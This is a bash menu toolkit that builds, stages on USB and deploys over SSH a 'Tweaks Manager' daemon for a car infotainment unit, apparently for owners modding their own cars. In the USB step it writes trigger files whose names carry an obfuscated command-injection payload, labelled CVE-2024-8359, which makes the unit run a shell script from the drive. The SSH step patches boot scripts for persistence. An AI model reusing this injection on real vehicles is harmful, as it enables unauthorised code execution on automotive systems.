#!/bin/bash
# ============================================================================
#  Tweaks Manager — Toolkit
# ============================================================================
#  Interactive menu to build and prepare the Tweaks Manager for CMU.
#
#    1  Build tweaksd              — cross-compile ARM static binary
#    2  Prepare USB                — detect drive, copy everything
#    3  SSH Deploy                 — push directly to CMU over SSH
#    4  SSH Validate               — check installation on CMU
#    5  SSH Reboot CMU
#    S  SSH Shell (interactive)
#    0  Exit
# ============================================================================
if [ -z "${BASH_VERSION:-}" ]; then
  exec /bin/bash "$0" "$@"
fi

set -u
DIR="$(cd "$(dirname "$0")" && pwd)"

# SSH config (optional — only needed for menu 3-5/S)
KEY="$DIR/../mazda-hud-toolkit/id_rsa_cmu"
CMU=cmu@192.168.53.1
PORT=36000

if [ -f "$KEY" ]; then
  chmod 600 "$KEY" 2>/dev/null
  SSHOPTS="-i $KEY -o PubkeyAcceptedAlgorithms=+ssh-rsa -o StrictHostKeyChecking=no -o ConnectTimeout=15 -o ServerAliveInterval=5 -o ServerAliveCountMax=3 -o TCPKeepAlive=yes"
  SSH="ssh $SSHOPTS -p $PORT $CMU"
  SCP="scp $SSHOPTS -P $PORT"
  HAS_SSH=1
else
  HAS_SSH=0
fi

# --- colors ------------------------------------------------------------------
if [ -t 1 ]; then
  C_R=$'\033[31m';   C_G=$'\033[32m';   C_Y=$'\033[33m'
  C_B=$'\033[34m';   C_M=$'\033[35m';   C_C=$'\033[36m'
  C_BR=$'\033[1;31m';C_BG=$'\033[1;32m';C_BY=$'\033[1;33m'
  C_BC=$'\033[1;36m';C_BM=$'\033[1;35m'
  C_BOLD=$'\033[1m'; C_DIM=$'\033[2m';  C_0=$'\033[0m'
else
  C_R="";C_G="";C_Y="";C_B="";C_M="";C_C=""
  C_BR="";C_BG="";C_BY="";C_BC="";C_BM=""
  C_BOLD="";C_DIM="";C_0=""
fi

ok(){   printf "%s✓%s %s\n"  "$C_BG" "$C_0" "$*"; }
err(){  printf "%s✗%s %s\n"  "$C_BR" "$C_0" "$*"; }
warn(){ printf "%s!%s %s\n"  "$C_BY" "$C_0" "$*"; }
info(){ printf "%s▸%s %s\n"  "$C_BC" "$C_0" "$*"; }
hdr(){  echo; printf "%s═══ %s ═══%s\n" "$C_BC" "$*" "$C_0"; }

# ============================================================================
#  1. Build
# ============================================================================
build() {
  hdr "Build tweaksd (ARM musl static)"

  if ! command -v zig >/dev/null 2>&1; then
    err "zig not found — install with: brew install zig"
    return 1
  fi

  info "building..."
  if make -C "$DIR/tweaksd" clean all 2>&1 | sed 's/^/  /'; then
    local sz
    sz=$(wc -c < "$DIR/tweaksd/tweaksd" | tr -d ' ')
    local typ
    typ=$(file "$DIR/tweaksd/tweaksd" 2>/dev/null)
    echo
    if echo "$typ" | grep -q "ARM.*statically linked"; then
      ok "tweaksd: ARM static, $sz bytes"
    else
      warn "tweaksd built ($sz bytes) but type: $typ"
    fi
  else
    err "build failed"
    return 1
  fi
}

# ============================================================================
#  2. Prepare USB
# ============================================================================
prepare_usb() {
  hdr "Prepare USB drive"

  # Check binary exists
  if [ ! -f "$DIR/tweaksd/tweaksd" ]; then
    warn "tweaksd not built yet — building now..."
    build || { err "cannot prepare USB without tweaksd binary"; return 1; }
  fi

  # Detect USB drives
  info "detecting external USB drives..."
  echo

  local tmp
  tmp=$(mktemp -t twkusb) || { err "mktemp failed"; return 1; }

  # Find mounted volumes that look like USB drives (external, removable)
  # Method 1: diskutil (macOS)
  if command -v diskutil >/dev/null 2>&1; then
    diskutil list external 2>/dev/null | grep -E '^/dev/disk[0-9]+ \(external' > "$tmp"

    set --
    local n=0
    local line id dev sz name vol
    while IFS= read -r line; do
      id="${line%% *}"
      dev="${id##*/}"
      sz=$(diskutil info "$id" 2>/dev/null | awk -F': *' '/^ *Disk Size/{print $2; exit}')
      name=$(diskutil info "$id" 2>/dev/null | awk -F': *' '/^ *Device \/ Media Name/{print $2; exit}')
      # Find volume mount point
      vol=$(diskutil list "$id" 2>/dev/null | grep -oE '/Volumes/[^ ]+' | head -1)
      if [ -z "$vol" ]; then
        # Try to find mounted partition
        vol=$(mount | grep "${id}s" | awk '{print $3}' | head -1)
      fi
      if [ -z "$vol" ]; then
        vol="(not mounted)"
      fi
      n=$((n+1))
      set -- "$@" "$vol|${sz:-?} — ${name:-USB drive}"
    done < "$tmp"
    rm -f "$tmp"

    # Also check for already-mounted /Volumes that aren't system
    for v in /Volumes/*/; do
      [ -d "$v" ] || continue
      local vname="${v%/}"
      vname="${vname##*/}"
      case "$vname" in
        "Macintosh HD"|"Macintosh HD - Data"|"Recovery"|"Preboot") continue ;;
      esac
      # Check if already found
      local found=0
      local e
      for e in "$@"; do
        if echo "$e" | grep -q "$vname"; then found=1; break; fi
      done
      if [ "$found" -eq 0 ]; then
        local dsz
        dsz=$(df -h "/Volumes/$vname" 2>/dev/null | tail -1 | awk '{print $2}')
        n=$((n+1))
        set -- "$@" "/Volumes/$vname|${dsz:-?} — $vname"
      fi
    done
  else
    # Linux: check /media, /mnt, /run/media
    for mp in /media/*/* /mnt/* /run/media/*/*; do
      [ -d "$mp" ] || continue
      local dsz
      dsz=$(df -h "$mp" 2>/dev/null | tail -1 | awk '{print $2}')
      n=$((n+1))
      set -- "$@" "$mp|${dsz:-?} — $(basename "$mp")"
    done
  fi

  if [ "$#" -eq 0 ]; then
    err "no external USB drive found"
    info "plug in a FAT32-formatted USB drive and try again"
    return 1
  fi

  echo "Pick USB drive to prepare:"
  echo
  local i=1
  local e mnt lbl
  for e in "$@"; do
    mnt="${e%%|*}"
    lbl="${e#*|}"
    printf "  %s%d%s  %-30s  %s\n" "$C_BOLD" "$i" "$C_0" "$mnt" "$lbl"
    i=$((i+1))
  done
  printf "  %s0%s  cancel\n" "$C_BOLD" "$C_0"
  echo
  printf "> "
  read CH
  case "$CH" in
    ""|0) warn "cancelled"; return 0 ;;
    [1-9]|[1-9][0-9]) : ;;
    *) warn "invalid"; return 0 ;;
  esac
  if [ "$CH" -lt 1 ] || [ "$CH" -gt "$#" ]; then
    warn "invalid choice"; return 0
  fi

  local sel USB
  eval "sel=\${$CH}"
  USB="${sel%%|*}"

  if [ "$USB" = "(not mounted)" ]; then
    err "drive not mounted — mount it first"
    return 1
  fi
  if [ ! -d "$USB" ]; then
    err "mount point does not exist: $USB"
    return 1
  fi

  echo
  info "target: $USB"
  echo

  # ── Copy files ──

  export COPYFILE_DISABLE=1

  info "1/8 · trampoline"
  cp "$DIR/usb/t" "$USB/t" || { err "copy t failed"; return 1; }
  chmod 755 "$USB/t"
  ok "  trampoline 't'"

  info "2/8 · runner"
  cp "$DIR/usb/tweaks.sh" "$USB/tweaks.sh" || { err "copy tweaks.sh failed"; return 1; }
  chmod 755 "$USB/tweaks.sh"
  ok "  runner 'tweaks.sh'"

  info "3/8 · trigger files"
  for f in dataRetrieval_config.txt jci-autoupdate; do
    if [ -f "$DIR/usb/$f" ]; then
      cp "$DIR/usb/$f" "$USB/$f"
      ok "  $f"
    fi
  done

  info "4/8 · installer files"
  mkdir -p "$USB/tweaks-manager/installer"
  cp "$DIR/installer/tweaksd" "$USB/tweaks-manager/installer/tweaksd" || { err "copy failed"; return 1; }
  chmod 755 "$USB/tweaks-manager/installer/tweaksd"
  ok "  tweaksd binary: $(wc -c < "$USB/tweaks-manager/installer/tweaksd" | tr -d ' ') bytes"
  mkdir -p "$USB/tweaks-manager/lib"
  cp "$DIR/lib/patch.sh" "$USB/tweaks-manager/lib/patch.sh" || { err "copy patch.sh failed"; return 1; }
  ok "  patch.sh"

  cp "$DIR/VERSION" "$USB/tweaks-manager/VERSION" || { err "copy VERSION failed"; return 1; }
  ok "  VERSION $(cat "$DIR/VERSION" | tr -d '[:space:]')"

  info "5/8 · Settings icon (userjs)"
  mkdir -p "$USB/tweaks-manager/jci-app"
  cp "$DIR/jci-app/tweaks-menu.js" "$USB/tweaks-manager/jci-app/" || { err "copy failed"; return 1; }
  ok "  tweaks-menu.js"

  info "6/8 · wizard web UI"
  if [ -d "$DIR/wizard" ]; then
    mkdir -p "$USB/wizard"
    cp -R "$DIR/wizard/"* "$USB/wizard/"
    ok "  wizard UI copied"
  else
    warn "  wizard/ not found — web UI will show fallback page"
  fi

  info "7/8 · stock firmware scripts"
  if [ -d "$DIR/stock-scripts" ]; then
    mkdir -p "$USB/tweaks-manager/stock-scripts"
    cp "$DIR/stock-scripts/"* "$USB/tweaks-manager/stock-scripts/" 2>/dev/null || true
    ok "  stock-scripts copied"
  else
    warn "  stock-scripts/ not found — recovery will use clean stub"
  fi

  info "8/8 · tweaks"
  mkdir -p "$USB/tweaks-manager/tweaks"
  local tweak_count=0
  for tweak_dir in "$DIR/tweaks"/*/; do
    [ -d "$tweak_dir" ] || continue
    local tweak_id
    tweak_id=$(basename "$tweak_dir")
    mkdir -p "$USB/tweaks-manager/tweaks/$tweak_id"
    cp -R "$tweak_dir"* "$USB/tweaks-manager/tweaks/$tweak_id/" 2>/dev/null || true
    tweak_count=$((tweak_count+1))
  done
  ok "  $tweak_count tweaks copied"

  # ── .up injection payloads (CVE-2024-8359) ──
  info "creating .up trigger files..."
  local UP_MNT='$(awk -v f=%c '"'"'BEGIN{s=f f f f f f f f f f f f f f f f f f f;system(sprintf(s,115,104,32,47,109,110,116,47,115,100,91,97,98,99,100,93,49,47,116))}'"'"').up'
  local UP_TMP='$(awk -v f=%c '"'"'BEGIN{s=f f f f f f f f f f f f f f f f f f f f f f f;system(sprintf(s,115,104,32,47,116,109,112,47,109,110,116,47,115,100,91,97,98,99,100,93,49,47,116))}'"'"').up'
  : > "$USB/${UP_MNT}" || warn "could not create .up payload (mnt)"
  : > "$USB/${UP_TMP}" || warn "could not create .up payload (tmp/mnt)"
  local up_count
  up_count=$(find "$USB" -maxdepth 1 -name '*.up' 2>/dev/null | wc -l | tr -d ' ')
  ok "  $up_count .up trigger files created"

  # Strip macOS junk (before MD5SUM)
  find "$USB" \( -name '._*' -o -name '.DS_Store' -o -name '.Trashes' \
       -o -name '.Spotlight-V100' -o -name '.fseventsd' \) \
    -exec rm -rf {} + 2>/dev/null || true

  # ── MD5SUM ──
  info "generating MD5SUM..."
  ( export COPYFILE_DISABLE=1; cd "$USB" && find . -type f \
      ! -name '*.up' ! -name 'MD5SUM' ! -name '.DS_Store' ! -name '._*' \
      ! -path './.Spotlight-V100/*' ! -path './.fseventsd/*' ! -path './.Trashes/*' \
      -exec md5 -r {} + | sed 's/ \.\// /' | sed 's/ /  /' > MD5SUM )
  local md5_count
  md5_count=$(wc -l < "$USB/MD5SUM" 2>/dev/null | tr -d ' ')
  ok "  MD5SUM generated ($md5_count files)"

  # Final macOS junk cleanup (writing MD5SUM can trigger new AppleDouble files)
  find "$USB" \( -name '._*' -o -name '.DS_Store' \) -exec rm -f {} + 2>/dev/null || true

  sync

  # ── Verify ──
  echo
  info "verifying..."
  local problems=0
  for f in t tweaks.sh \
           tweaks-manager/installer/tweaksd \
           tweaks-manager/jci-app/tweaks-menu.js \
           tweaks-manager/lib/patch.sh \
           tweaks-manager/VERSION \
           wizard/index.html; do
    if [ -f "$USB/$f" ]; then
      local src_md5 dst_md5
      case "$f" in
        t)                                       src_md5=$(md5 -q "$DIR/usb/t" 2>/dev/null) ;;
        tweaks.sh)                               src_md5=$(md5 -q "$DIR/usb/tweaks.sh" 2>/dev/null) ;;
        tweaks-manager/installer/tweaksd)        src_md5=$(md5 -q "$DIR/installer/tweaksd" 2>/dev/null) ;;
        tweaks-manager/jci-app/tweaks-menu.js)   src_md5=$(md5 -q "$DIR/jci-app/tweaks-menu.js" 2>/dev/null) ;;
        tweaks-manager/lib/patch.sh)             src_md5=$(md5 -q "$DIR/lib/patch.sh" 2>/dev/null) ;;
        tweaks-manager/VERSION)                  src_md5=$(md5 -q "$DIR/VERSION" 2>/dev/null) ;;
        wizard/index.html)                       src_md5=$(md5 -q "$DIR/wizard/index.html" 2>/dev/null) ;;
      esac
      dst_md5=$(md5 -q "$USB/$f" 2>/dev/null)
      if [ "$src_md5" = "$dst_md5" ]; then
        ok "  $f"
      else
        err "  $f — md5 mismatch!"; problems=$((problems+1))
      fi
    else
      err "  MISSING: $f"; problems=$((problems+1))
    fi
  done

  # Check for AppleDouble junk
  local junk
  junk=$(find "$USB/tweaks-manager" -name '._*' 2>/dev/null | wc -l | tr -d ' ')
  if [ "${junk:-0}" -gt 0 ]; then
    err "  $junk AppleDouble sidecar files leaked"; problems=$((problems+1))
  fi

  echo
  if [ "$problems" -eq 0 ]; then
    ok "═══ USB READY ═══"
    echo
    info "structure:"
    find "$USB/tweaks-manager" -type f 2>/dev/null | sed "s|$USB/||" | sort | head -30 | sed 's/^/  /'
    echo
    info "install: insert USB → CMU detects .up → t → tweaks.sh → tweaksd temp server"
  else
    err "$problems problem(s) — check USB and try again"
  fi
}

# ============================================================================
#  SSH helpers
# ============================================================================
check_ssh() {
  if [ "$HAS_SSH" -eq 0 ]; then
    err "SSH key not found: $KEY"
    return 1
  fi
  if ping -c 2 -t 2 192.168.53.1 >/dev/null 2>&1 && \
     $SSH 'uname -a && uptime' 2>/dev/null; then
    ok "SSH ok"
  else
    err "SSH not reachable"
    return 1
  fi
}

push_file() {
  local src="$1" dst="$2" label="${3:-$(basename "$1")}"
  [ -f "$src" ] || { err "missing: $src"; return 1; }
  local want
  want=$(md5 -q "$src" 2>/dev/null || md5sum "$src" 2>/dev/null | awk '{print $1}')
  info "  → $label  →  $dst"
  local i=1 got
  while [ "$i" -le 3 ]; do
    [ "$i" -gt 1 ] && { warn "    retry $i/3..."; sleep 2; }
    if $SCP "$src" "$CMU:$dst" 2>&1 | sed 's/^/      /'; then
      got=$($SSH "md5sum '$dst' 2>/dev/null | awk '{print \$1}'" 2>/dev/null)
      if [ "$got" = "$want" ]; then ok "    verified"; return 0; fi
      warn "    md5 mismatch"
    fi
    i=$((i+1))
  done
  err "  failed after 3 attempts"; return 1
}

# ============================================================================
#  3. SSH Deploy
# ============================================================================
ssh_deploy() {
  hdr "SSH Deploy to CMU"
  [ -f "$DIR/tweaksd/tweaksd" ] || { err "tweaksd not built"; return 1; }
  local problems=0

  info "1/5 · remount rw"
  $SSH 'mount -o remount,rw /' || { err "remount failed"; return 1; }

  info "2/5 · tweaksd daemon"
  $SSH 'mkdir -p /data_persist/tweaks/installer /data_persist/tweaks/installed /data_persist/tweaks/backups /data_persist/tweaks/scripts /data_persist/tweaks/lib'
  push_file "$DIR/tweaksd/tweaksd" "/data_persist/tweaks/installer/tweaksd" || problems=$((problems+1))
  $SSH 'chmod 755 /data_persist/tweaks/installer/tweaksd'
  push_file "$DIR/lib/patch.sh" "/data_persist/tweaks/lib/patch.sh" || problems=$((problems+1))
  $SSH 'chmod 755 /data_persist/tweaks/lib/patch.sh'
  local ver
  ver=$(cat "$DIR/VERSION" 2>/dev/null | tr -d '[:space:]')
  $SSH "echo '$ver' > /data_persist/tweaks/VERSION"

  info "3/5 · Opera userjs (settings icon)"
  $SSH 'mkdir -p /jci/opera/opera_dir/userjs'
  push_file "$DIR/jci-app/tweaks-menu.js" "/jci/opera/opera_dir/userjs/tweaks-menu.js" || problems=$((problems+1))
  # Clean up old bootstrap/app approach
  $SSH 'rm -f /jci/opera/opera_dir/userjs/tweaks-bootstrap.js /jci/opera/opera_dir/userjs/tweaksApp.js'
  $SSH '
    INI=/jci/opera/opera_home/opera.ini
    if grep -q "User JavaScript=0" "$INI" 2>/dev/null; then
      sed -i "s/User JavaScript=0/User JavaScript=1/" "$INI"
    elif ! grep -q "User JavaScript=1" "$INI" 2>/dev/null; then
      sed -i "/\[User Prefs\]/a User JavaScript=1" "$INI"
    fi
  '

  info "4/5 · boot autostart (stage_wifi.sh)"
  $SSH '
    STAGE_WIFI="/jci/scripts/stage_wifi.sh"
    STAGE2="/jci/scripts/stage_2.sh"
    # Migrate: remove old stage_2.sh block
    if grep -q "# tweaks:tweaksd-autostart:begin" "$STAGE2" 2>/dev/null; then
      PLIB="/data_persist/tweaks/lib/patch.sh"
      if [ -f "$PLIB" ]; then
        . "$PLIB"
        patch_begin "$STAGE2"
        patch_remove_block "tweaks:tweaksd-autostart" "migrate to stage_wifi"
        patch_commit
      else
        awk "/# tweaks:tweaksd-autostart:begin/{skip=1;next} /# tweaks:tweaksd-autostart:end/{skip=0;next} !skip" \
          "$STAGE2" > "$STAGE2.tmp" && mv "$STAGE2.tmp" "$STAGE2"
      fi
      echo "    migrated: removed tweaksd from stage_2.sh"
    fi
    if grep -q "tweaksd" "$STAGE2" 2>/dev/null; then
      sed -i "/# Tweaks Manager/d" "$STAGE2" 2>/dev/null
      sed -i "/tweaksd/d" "$STAGE2" 2>/dev/null
      echo "    cleaned legacy tweaksd from stage_2.sh"
    fi
    # Add to stage_wifi.sh (alongside SSH)
    if [ -f "$STAGE_WIFI" ]; then
      if grep -q "# tweaks:tweaksd-autostart:begin" "$STAGE_WIFI"; then
        echo "    tweaksd already in stage_wifi.sh"
      else
        PLIB="/data_persist/tweaks/lib/patch.sh"
        if [ -f "$PLIB" ]; then
          . "$PLIB"
          patch_begin "$STAGE_WIFI"
          patch_append_block "tweaks:tweaksd-autostart" '"'"'/data_persist/tweaks/installer/tweaksd 2>/dev/null'"'"'
          patch_commit
        else
          cat >> "$STAGE_WIFI" << "WIFIEOF"

# tweaks:tweaksd-autostart:begin
/data_persist/tweaks/installer/tweaksd 2>/dev/null
# tweaks:tweaksd-autostart:end
WIFIEOF
        fi
        echo "    added tweaksd to stage_wifi.sh"
      fi
    else
      echo "    WARN: stage_wifi.sh not found"
    fi
    # Clean up legacy autorun (broken remnant from v1.3.1 uninstall bug)
    AUTORUN="/data_persist/dev/bin/autorun"
    if [ -f "$AUTORUN" ]; then
      if grep -q "tweaksd" "$AUTORUN" 2>/dev/null; then
        sed -i "/tweaksd/d" "$AUTORUN"
        sed -i "/# Tweaks Manager daemon/d" "$AUTORUN"
        echo "    cleaned tweaksd from autorun"
      fi
      LINES=$(grep -cv "^[[:space:]]*$" "$AUTORUN" 2>/dev/null || echo 0)
      if [ "$LINES" -le 3 ]; then
        CONTENT=$(grep -v "^[[:space:]]*$\|^#" "$AUTORUN" 2>/dev/null || true)
        case "$CONTENT" in
          *fi*|*sleep*|"") rm -f "$AUTORUN"; echo "    removed broken autorun" ;;
        esac
      fi
    fi
  '

  info "5/5 · cleanup + finalize"
  local ver
  ver=$(cat "$DIR/VERSION" 2>/dev/null | tr -d '[:space:]')
  ver="${ver:-0.0.0}"
  $SSH "
    # Legacy cleanup
    sed -i '/_tweaks\//d' /jci/gui/index.html 2>/dev/null
    rm -rf /jci/gui/apps/_tweaks 2>/dev/null
    for SM in /jci/sm/sm.conf /jci/sm/sm_WCP.conf; do
      [ -f \"\$SM\" ] && awk '/<service.*name=\"tweaksd\"/{skip=1} /<\\/service>/{if(skip){skip=0;next}} !skip' \"\$SM\" > \"\$SM.tmp\" && mv \"\$SM.tmp\" \"\$SM\"
    done
    echo 'installed' > /data_persist/tweaks/tweaksd_installed
    echo '$ver' >> /data_persist/tweaks/tweaksd_installed
    date '+%Y-%m-%d %H:%M:%S' >> /data_persist/tweaks/tweaksd_installed
    mount -o remount,ro / 2>/dev/null; sync
  "

  if [ "$problems" -eq 0 ]; then
    ok "deploy complete"
    info "starting tweaksd..."
    $SSH 'killall tweaksd 2>/dev/null; sleep 1; /data_persist/tweaks/installer/tweaksd &' 2>/dev/null
    sleep 2
    local api
    api=$($SSH 'wget -q -O- http://127.0.0.1:8035/api/version 2>/dev/null || curl -s http://127.0.0.1:8035/api/version 2>/dev/null' 2>/dev/null)
    if echo "$api" | grep -q "version"; then
      ok "API: $api"
    fi
    info "reboot CMU (option 5) to load tweaks-menu.js into Settings"
  else
    err "$problems problem(s) during deploy"
  fi
}

# ============================================================================
#  4. SSH Validate
# ============================================================================
ssh_validate() {
  hdr "Validate installation"
  $SSH '
    echo "── tweaksd ──"
    echo "  binary: $([ -x /data_persist/tweaks/installer/tweaksd ] && echo OK || echo MISSING)"
    echo "  running: $(pgrep tweaksd | wc -l)"
    echo "  API: $(wget -q -O- http://127.0.0.1:8035/api/version 2>/dev/null || curl -s http://127.0.0.1:8035/api/version 2>/dev/null || echo FAIL)"
    echo
    echo "── userjs (settings icon) ──"
    echo "  User JavaScript: $(grep "User JavaScript" /jci/opera/opera_home/opera.ini 2>/dev/null)"
    ls -la /jci/opera/opera_dir/userjs/tweaks-menu.js 2>/dev/null | sed "s/^/  /" || echo "  MISSING"
    echo
    echo "── boot autostart ──"
    if grep -q "tweaksd" /jci/scripts/stage_wifi.sh 2>/dev/null; then
      echo "  stage_wifi.sh: OK"
    else
      echo "  stage_wifi.sh: NOT FOUND"
    fi
    if grep -q "tweaksd" /jci/scripts/stage_2.sh 2>/dev/null; then
      echo "  stage_2.sh: LEGACY (should migrate)"
    fi
    grep tweaksd /data_persist/dev/bin/autorun 2>/dev/null | sed "s/^/  (legacy autorun) /" || true
    echo
    echo "── install ──"
    cat /data_persist/tweaks/tweaksd_installed 2>/dev/null | sed "s/^/  /" || echo "  NOT INSTALLED"
    echo
    echo "── system ──"
    echo "  fw: $(grep JCI_SW_VER /jci/version.ini 2>/dev/null | sed "s/.*=\"//" | sed "s/\".*//")"
    echo "  clock: $(date)"
    echo "  legacy index.html: $(grep -c "_tweaks/" /jci/gui/index.html 2>/dev/null || echo 0) refs"
    echo "  legacy sm.conf: $(grep -c tweaksd /jci/sm/sm.conf 2>/dev/null || echo 0) refs"
  '
}

# ============================================================================
#  MENU
# ============================================================================
while :; do
  echo
  printf "%s Tweaks Manager Toolkit %s\n" "$C_BOLD" "$C_0"

  printf "\n%s══════════════════════════════════════════════════════════%s\n" "$C_BG" "$C_0"
  printf "%s  LOCAL%s\n" "$C_BG" "$C_0"
  printf "%s══════════════════════════════════════════════════════════%s\n" "$C_BG" "$C_0"
  printf "  %s1%s   Build tweaksd  (cross-compile ARM binary)\n"           "$C_BOLD" "$C_0"
  printf "  %s2%s   Prepare USB  %s★ pick drive, copy everything%s\n"     "$C_BOLD" "$C_0" "$C_BM" "$C_0"

  printf "\n%s══════════════════════════════════════════════════════════%s\n" "$C_BY" "$C_0"
  printf "%s  SSH  (requires CMU WiFi connection)%s\n" "$C_BY" "$C_0"
  printf "%s══════════════════════════════════════════════════════════%s\n" "$C_BY" "$C_0"
  printf "  %s3%s   Deploy  (push all files to CMU)\n"                     "$C_BOLD" "$C_0"
  printf "  %s4%s   Validate  (check installation)\n"                      "$C_BOLD" "$C_0"
  printf "  %s5%s   Reboot CMU\n"                                          "$C_BOLD" "$C_0"
  printf "  %sS%s   Shell  (interactive SSH)\n"                             "$C_BOLD" "$C_0"

  printf "\n%s══════════════════════════════════════════════════════════%s\n" "$C_DIM" "$C_0"
  printf "  %s9%s   Check SSH\n" "$C_BOLD" "$C_0"
  printf "  %s0%s   Exit\n"      "$C_BOLD" "$C_0"
  echo

  printf "> "
  read C
  case "$C" in
    1) build ;;
    2) prepare_usb ;;
    3) check_ssh && ssh_deploy ;;
    4) check_ssh && ssh_validate ;;
    5) check_ssh && { $SSH 'sync && reboot'; ok "reboot sent"; } ;;
    S|s) check_ssh && $SSH ;;
    9) check_ssh ;;
    0|q|Q|"") exit 0 ;;
    *) warn "invalid" ;;
  esac
done
